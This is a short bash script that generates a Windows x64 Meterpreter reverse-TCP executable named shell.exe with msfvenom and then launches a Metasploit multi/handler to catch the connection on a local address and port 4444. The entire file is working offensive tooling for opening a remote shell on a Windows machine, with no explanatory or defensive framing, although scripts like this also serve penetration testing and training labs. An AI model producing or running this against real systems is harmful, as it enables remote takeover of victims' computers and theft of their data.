#!/bin/bash

LHOST=192.168.1.2
LPORT=4444
PAYLOAD=windows/x64/meterpreter/reverse_tcp
FILE=shell.exe
ARCH=x64

# Generate payload
msfvenom -p $PAYLOAD --platform windows -a $ARCH LHOST=$LHOST LPORT=$LPORT -f exe -o $FILE

# Start handler automatically
msfconsole -q -x "
use exploit/multi/handler;
set payload $PAYLOAD;
set LHOST $LHOST;
set LPORT $LPORT;
run;
"
